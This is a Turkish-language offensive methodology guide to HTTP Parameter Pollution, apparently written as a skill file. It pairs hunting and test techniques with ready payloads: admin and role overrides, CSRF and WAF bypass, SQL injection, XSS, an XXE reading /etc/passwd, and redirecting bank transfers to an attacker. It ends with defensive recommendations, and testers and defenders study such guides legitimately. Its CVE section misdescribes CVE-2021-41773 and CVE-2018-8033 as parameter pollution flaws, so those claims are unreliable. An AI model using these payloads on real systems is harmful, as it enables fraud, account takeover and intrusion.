---
name: offensive-parameter-pollution
description: "offensive-parameter-pollution yetenek ve analiz rehberi."
---
## Tam Metodoloji

# HTTP Parameter Pollution (HPP)

## Mekanizmalar

HTTP Parameter Pollution (HPP), web uygulamalarının ve sunucuların aynı parametre adının birden çok geçişini (occurrence) nasıl işlediğini sömüren bir web saldırı tekniğidir. Web uygulaması mükerrer parametreler aldığında, farklı teknolojiler bunları farklı biçimde işler:

```mermaid
flowchart TD
    subgraph "HTTP Parameter Pollution"
    A[Multiple occurrences of same parameter] --> B{Server Technology}
    B -->|ASP.NET/IIS| C[Uses first occurrence]
    B -->|PHP/Apache| D[Uses last occurrence]
    B -->|JSP/Tomcat| E[Uses first occurrence]
    B -->|Perl CGI| F[Concatenates with comma]
    B -->|Python/Flask| G[Builds array of values]
    B -->|Node.js/Express| H[Uses first occurrence]
    end
```

### Parametre İşleme Davranışları

- **ASP.NET/IIS**: Parametrenin ilk geçişini kullanır
- **PHP/Apache**: Son geçişini kullanır
- **JSP/Tomcat**: İlk geçişini kullanır
- **Perl CGI/Apache**: Tüm geçişleri virgülle birleştirir
- **Python/Flask**: Değerlerden bir dizi oluşturur
- **Node.js/Express**: Varsayılan olarak ilk geçişini kullanır

### Notlar ve modern istisnalar

- Node.js `express` ya `querystring` (ilk kazanır) ya `qs` (diziler/son kazanır) kullanır. `app.set('query parser', 'extended')` davranışı değiştirir. Birçok middleware diziler için `param[]=a&param[]=b` varsayar; `[]` olmadan yapılan mükerrer kullanım sürpriz sonuçlar doğurabilir.
- Spring MVC/Spring Boot bağlayıcıları (binder) mükerrerleri çoğu zaman listelere toplar; API gateway'ler (Kong, APIGEE, NGINX, Cloudflare) backend'den farklı biçimde birleştirebilir/normalize edebilir.
- JSON mükerrer anahtarları: Çoğu ayrıştırıcı son-kazanır (last-wins) kabul eder; bazı gateway'ler mükerrerleri reddederken backend kabul eder ve öncelik boşlukları doğar.
- Çerezler: Mükerrer çerez adları ve virgül/noktalı virgül işleme proxy'lere/ajanlara göre değişir.

HPP saldırıları, bu tutarsızlıkları uygulama katmanları, sunucular, proxy'ler ve framework'ler arasındaki parametre işleme farklılıkları üzerinden kullanır. İki ana HPP türü vardır:

1. **Sunucu tarafı HPP**: Sunucunun birden çok parametre işleme davranışını sömürmek
2. **İstemci tarafı HPP**: Sonradan istemci tarafı kod tarafından işlenecek parametreleri manipüle etmek

## Hunt

### HPP Zafiyetlerinin Tespiti

```mermaid
sequenceDiagram
    participant Attacker
    participant WebApp
    participant Backend

    Attacker->>WebApp: Request with duplicate parameter<br/>param=safe&param=malicious
    Note over WebApp: Layer 1 processes first value
    WebApp->>Backend: Forward request to backend
    Note over Backend: Layer 2 processes last value
    Backend->>WebApp: Process with malicious value
    WebApp->>Attacker: Response
```

#### Parametre İşlemeyi Test Etmek

1. Formları ve istek parametrelerini tespit edin
2. Mükerrer parametreleri farklı değerlerle test edin:

   ```
   // Original request
   https://example.com/search?param=value1

   // Test request
   https://example.com/search?param=value1&param=value2
   ```

3. Uygulamanın davranışını gözleyin
4. Hangi değerin kullanıldığını tespit edin (ilk, son, birleştirilmiş)

#### Zafiyetli Senaryolar

- **Parametre Ezme (Parameter Overriding)**: Parametrelerin ezilebileceği yerleri arayın
- **İstek Proxy'leri**: İstekleri başka servislere ileten uygulamalar
- **Query String İşleme**: Query string'leri elle işleyen uygulamalar
- **Çok Katmanlı İşleme**: Parametrelerin birden çok katmandan geçtiği uygulamalar
- **OAuth/SAML Akışları**: Parametrelerin manipüle edilebileceği kimlik doğrulama akışları

### Test Teknikleri

#### URL Parametre Kirliliği

```
# Original URL
https://target.com/page?parameter=original_value

# Polluted URL
https://target.com/page?parameter=original_value&parameter=malicious_value
```

#### Form Parametre Kirliliği

1. Geçerli bir form gönderimini yakalayın
2. Farklı değerlerle mükerrer parametreler ekleyin:

   ```
   // Original POST body
   parameter=original_value

   // Modified POST body
   parameter=original_value&parameter=malicious_value
   ```

#### Hibrit Parametre Kirliliği

Parametreleri hem URL hem POST gövdesinde birleştirmek:

```
// URL
https://target.com/page?parameter=url_value

// POST body
parameter=body_value
```

#### JSON Parametre Kirliliği

JSON nesnelerinde mükerrer anahtarları test etmek:

```json
{
  "parameter": "value1",
  "parameter": "value2"
}
```

Ayrıca test edin:

```http
Cookie: role=user; role=admin
X-Role: user
X-Role: admin
```

Uygulamanın hangi değere güvendiğini gözlemleyin.

#### GraphQL Parametre Kirliliği

GraphQL sorguları, alias'lar, batch mutation'lar ve mükerrer değişkenler aracılığıyla kirletilebilir:

```graphql
# Alias pollution - bypass rate limits
query {
  a: user(id: 1) {
    name
    email
  }
  b: user(id: 2) {
    name
    email
  }
  c: user(id: 3) {
    name
    email
  }
  # ... repeat to z or beyond
}

# Variable pollution
query ($id: Int!, $id: Int!) {
  user(id: $id) {
    name
  }
}

# Batch mutation pollution
mutation {
  a: redeemCoupon(code: "SAVE50") {
    success
  }
  b: redeemCoupon(code: "SAVE50") {
    success
  }
  c: redeemCoupon(code: "SAVE50") {
    success
  }
}
```

#### WebSocket Parametre Kirliliği

WebSocket bağlantıları, kirletilmiş parametreleri upgrade isteğinde veya mesaj payload'larında taşıyabilir:

```http
GET /chat HTTP/1.1
Host: vulnerable.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13

# URL with polluted params
ws://vulnerable.com/chat?token=valid&token=malicious&room=1&room=admin
```

```json
// WebSocket message payload pollution
{
  "action": "sendMessage",
  "room": "public",
  "room": "admin",
  "message": "test"
}
```

#### Parametre Dizi Gösterimi Kirliliği

Farklı framework'ler dizi gösterimini farklı biçimde işler ve kirletme fırsatları doğar:

```http
# PHP - expects brackets
param[]=value1&param[]=value2

# Express (qs parser) - bracket optional
param=value1&param=value2

# Rails - numeric indices
param[0]=value1&param[1]=value2

# Mixed notation confusion
param=single&param[]=array1&param[0]=indexed
```

**Test stratejisi:**

1. `param=a&param=b` ile test edin (köşeli parantezsiz)
2. `param[]=a&param[]=b` ile test edin (dizi gösterimi)
3. `param[0]=a&param[1]=b` ile test edin (indeksli)
4. Ayrıştırıcıları şaşırtmak için gösterimleri karıştırın

#### Parametre Gizleme (Parameter Cloaking)

Filtreleri aşmak için kodlama ve büyük/küçük harf varyasyonları kullanmak:

```http
# URL encoding variations
param=value1&par%61m=value2
param=value1&PARAM=value2

# Double/triple encoding
param=value1&par%2561m=value2

# Unicode normalization
param=value1&pαram=value2  # Greek alpha instead of 'a'

# Null byte injection (legacy)
param=value1&param%00=value2
```

## Zafiyetler

### Yaygın HPP Zafiyetleri

```mermaid
graph LR
    subgraph "HPP Attack Vectors"
    A[HTTP Parameter Pollution] --> B[Access Control Bypass]
    A --> C[Request Forgery Enhancement]
    A --> D[Data Manipulation]
    A --> E[API Vulnerabilities]

    B --> B1[Parameter Override]
    B --> B2[Permission Escalation]

    C --> C1[CSRF Token Bypass]
    C --> C2[SSRF Augmentation]

    D --> D1[SQL Query Manipulation]
    D --> D2[Filter Evasion]

    E --> E1[Parameter Precedence]
    E --> E2[OAuth Manipulation]
    end
```

#### Erişim Kontrolü Bypass'ı

- **Parametre Ezme**: Güvenlik ile ilgili parametreleri ezmek
  ```
  https://example.com/admin?access=false&access=true
  ```
- **Yetki Yükseltme**: Yönetici parametreleri eklemek
  ```
  https://example.com/profile?user=victim&user=admin
  ```

#### İstek Sahteciliği Güçlendirme (Request Forgery Enhancement)

- **CSRF Token Bypass'ı**: Anti-CSRF token'larını çoğaltmak
  ```
  https://example.com/transfer?token=valid_token&token=random_value&amount=1000
  ```
- **SSRF Güçlendirme**: Kısıtlı URL'leri ezmek
  ```
  https://example.com/fetch?url=safe.com&url=internal.server
  ```

#### Veri Manipülasyonu

- **SQL Sorgu Manipülasyonu**: SQL sorgularını etkilemek
  ```
  https://example.com/products?category=1&category=1 OR 1=1
  ```
- **Filtre Aşma (Filter Evasion)**: Girdi filtrelerini aşmak
  ```
  https://example.com/search?q=safe_value&q=<script>alert(1)</script>
  ```

#### API Zafiyetleri

- **Parametre Öncelik Karışıklığı**: API gateway ile backend arasında farklı parametre önceliği
- **GraphQL Parametre Kirliliği**: GraphQL sorgularında mükerrer değişkenler
- **OAuth Parametre Manipülasyonu**: OAuth yönlendirme akışlarını manipüle etmek
- **Başlık/Çerez Kirliliği**: CDN → WAF → uygulama katmanları boyunca çelişen başlık değerleri

### Etki Senaryoları

#### Kimlik Doğrulama Bypass'ı

```
# Application authenticates using the first parameter but authorizes using the last
https://example.com/login?role=user&role=admin
```

#### WAF Bypass'ı

```
# WAF checks the first parameter, backend processes the last
https://example.com/search?q=safe&q=<script>alert(1)</script>
```

#### HPP ile XML External Entity (XXE)

```
# Bypassing XML filtering by parameter pollution
https://example.com/upload?xml=safe&xml=<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
```

#### API Gateway ile Backend Önceliği (Precedence)

```
# Gateway picks first id, backend picks last id -> IDOR/AC bypass
/api/user?id=123&id=999
```

## Metodolojiler

### Araçlar

- **Burp Suite Pro**: Repeater ve Intruder ile parametre kirliliği testi
- **OWASP ZAP**: Parametre testi için HTTP fuzzer
- **Param Miner**: Gizli parametreleri keşfetmek için uzantı
- **HPP Finder**: HPP zafiyeti tespitine özgü araç
- **Burp Repeater (Paralel)**: Katmanlar arası önceliği hızlıca doğrulama
- **Schemathesis**: OpenAPI tanımlı endpoint'leri mükerrer alan işlemesine karşı fuzz etmek

### Test Metodolojisi

```mermaid
flowchart TD
    A[HPP Testing Methodology] --> B[Initial Discovery]
    A --> C[Exploit Development]
    A --> D[Impact Assessment]

    B --> B1[Map application parameters]
    B --> B2[Test duplicate parameters]
    B --> B3[Document behavior]

    C --> C1[Access control testing]
    C --> C2[Security control bypass]
    C --> C3[API security testing]

    D --> D1[Authentication bypass]
    D --> D2[Authorization bypass]
    D --> D3[Data manipulation]
```

#### İlk Keşif

1. Tüm uygulama parametrelerini haritalayın (URL, form, çerez, başlık)
2. Her parametreyi mükerrerlerle test edip davranışı gözlemleyin
3. Farklı uygulama bileşenlerinin parametre mükerrerliğini nasıl işlediğini belgeleyin

#### Web Uygulama Testi için HPP İstismarı

1. **Erişim Kontrol Testi**:

   ```
   # Test privileged parameter override
   https://example.com/admin?admin=false&admin=true

   # Test user context override
   https://example.com/profile?id=attacker&id=victim
   ```

2. **Güvenlik Kontrol Bypass'ı**:

   ```
   # Test CSRF token pollution
   token=legitimate&token=fake

   # Test parameter validation bypass
   param=valid_value&param=malicious_value
   ```

3. **API Güvenlik Testi**:

   ```
   # Test API parameter handling
   /api/v1/user?id=123&id=456

   # Test with different content types
   Content-Type: application/json
   {"id": "123", "id": "456"}
   ```

4. **HPP ile HTTP Request Smuggling**:

   ```
   # Testing inconsistent interpretation
   Transfer-Encoding: chunked
   Transfer-Encoding: identity
   ```

5. **Başlık/Çerez Kirliliği**:

```
Cookie: session=abc; session=attacker
X-Forwarded-Proto: http
X-Forwarded-Proto: https
```

### Gerçek Dünyadan Test Vakaları

#### E-ticaret Uygulaması Testi

```
# Price manipulation
https://shop.com/checkout?price=100&price=1

# Quantity override
https://shop.com/cart?quantity=1&quantity=100
```

#### Bankacılık Uygulaması Testi

```
# Amount parameter pollution
https://bank.com/transfer?amount=100&amount=10000

# Recipient override
https://bank.com/transfer?to=legitimate&to=attacker
```

#### CMS Yönetici Testi

```
# Permission bypass
https://cms.com/edit?permission=read&permission=write

# User impersonation
https://cms.com/admin?user=admin&user=victim
```

#### Sosyal Paylaşım Düğmesi Parametre Kirliliği

Sosyal paylaşım işlevselliğini etkileyen parametre kirliliğinin özel bir durumu:

1. **Test Metodolojisi**:

   ```
   # Original share URL
   https://target.com/article

   # Polluted share URL
   https://target.com/article?u=https://attacker.com&text=malicious_text
   ```

2. **Yaygın Parametreler**:
   - `u` veya `url`: Paylaşılacak URL
   - `text`: Paylaşım için özel metin
   - `title`: Paylaşılan içeriğin başlığı
   - `description`: Paylaşılan içeriğin açıklaması

3. **Etki**:
   - Kullanıcıları kötücül sitelere yönlendirmek
   - Paylaşılan içeriği değiştirmek
   - Sosyal mühendislik saldırıları
   - Marka itibarına zarar

4. **Test Adımları**:
   - Sosyal paylaşım işlevselliğini tespit edin
   - Orijinal paylaşım parametrelerini analiz edin
   - Kötücül parametreler ekleyin
   - Her sosyal platformu ayrı ayrı test edin
   - Kötücül içeriğin paylaşım önizlemesinde görünüp görünmediğini doğrulayın

## Gerçek Dünya Vakaları ve CVE'ler

### Öne Çıkan Parametre Kirliliği Zafiyetleri

1. **CVE-2021-41773 - Apache HTTP Server Path Traversal**:
   - URL yol normalleştirmesinde parametre kirliliği
   - Birden çok kodlanmış yol segmenti erişim kontrollerini aştı
   - Etki: CGI betikleri üzerinden uzaktan kod çalıştırma

2. **CVE-2018-8033 - Apache OFBiz**:
   - Kimlik doğrulama bypass'ında parametre kirliliği
   - Giriş formundaki mükerrer parametreler güvenlik kontrollerini aştı
   - Etki: Kimlik bilgisi olmadan yönetici erişimi

3. **OAuth Uygulamalarında HPP (Birden Çok Tedarikçi)**:
   - OAuth akışlarında mükerrer `redirect_uri` parametreleri
   - Gateway ilk parametreyi kontrol etti, backend sonuncuyu kullandı
   - Etki: Kötücül yönlendirme ile hesap devralma

4. **API Gateway vs Backend Önceliği (Bug Bounty)**:
   - AWS API Gateway ilk `id` parametresini işledi
   - Backend Lambda fonksiyonu son `id` parametresini işledi
   - Etki: Diğer kullanıcıların verisine erişime izin veren IDOR

5. **GraphQL Hız Limiti Bypass'ı (Birden Çok Platform)**:
   - Alias'lı sorgular istek başına hız limitlerini aştı
   - Tek istekte 100+ özdeş operasyon
   - Etki: Hesap numaralandırma (enumeration), kaynak tükenmesi

6. **HPP ile WAF Bypass'ı (Genel)**:
   - WAF XSS/SQLi için ilk parametreyi inceledi
   - Backend son parametreyi işledi
   - Etki: Enjeksiyon saldırıları için tam WAF bypass'ı

### Etki Derecelendirmeleri

- **Kritik**: HPP, kimlik doğrulama/yetkilendirme bypass'ı veya RCE sağlar
- **Yüksek**: HPP, WAF bypass'ı, ödeme manipülasyonu veya yetki yükseltmeye izin verir
- **Orta**: HPP, hız sınırlama veya doğrulama kontrollerini aşar
- **Düşük**: HPP, asgari güvenlik etkisi olan mantık hatalarına yol açar

### Yaygın Bug Bounty Hedefleri

- E-ticaret ödeme (checkout) akışları (fiyat/adet parametreleri)
- OAuth/SAML yönlendirme parametreleri
- Sayfalama/filtreleme içeren API endpoint'leri
- Dosya adı/yol parametreli dosya yükleme
- Sosyal paylaşım işlevselliği
- Ödeme işleme entegrasyonları
- Çok adımlı sihirbazlar/formlar

## Çözüm Önerileri

- **Tutarlı Parametre İşleme**: Tüm uygulama katmanlarında tutarlı işleme uygulayın
- **Parametre Doğrulama**: İşlemeden önce parametreleri doğrulayın
- **Framework Farkındalığı**: Framework'ünüzün mükerrer parametreleri nasıl işlediğini anlayın
- **Web Uygulama Güvenlik Duvarı (WAF)**: Parametre kirliliği girişimlerini tespit edecek biçimde WAF yapılandırın
- **API Gateway Kuralları**: Mükerrer parametreleri reddedecek kurallar uygulayın
- **Kanonikleştirme (Canonicalization)**: İşlemeden önce parametreleri standart biçime çevirin
- **Şema Dayatma (Schema Enforcement)**: Mükerrerleri ve beklenmedik alanları reddetmek için JSON Schema/OpenAPI doğrulaması kullanın
- **Kenarda Mükerrerleri Düşürme (Drop Duplicates at the Edge)**: Parametreleri CDN/API gateway'de normalize edin ve olayları loglayın
- **Açık Ayrıştırıcı Ayarları (Explicit Parser Settings)**: Örn. Express'te özel bir query parser ayarlayın ve diziler için `[]` soneki olmadan mükerrerleri açıkça yasaklayın
- **GraphQL Sorgu Karmaşıklık Limitleri**: Maksimum sorgu derinliği ve alias sayısı dayatın
- **WebSocket Frame Doğrulama**: WS mesaj yapılarını HTTP parametre işlemesiyle tutarlı biçimde ayrıştırın ve doğrulayın

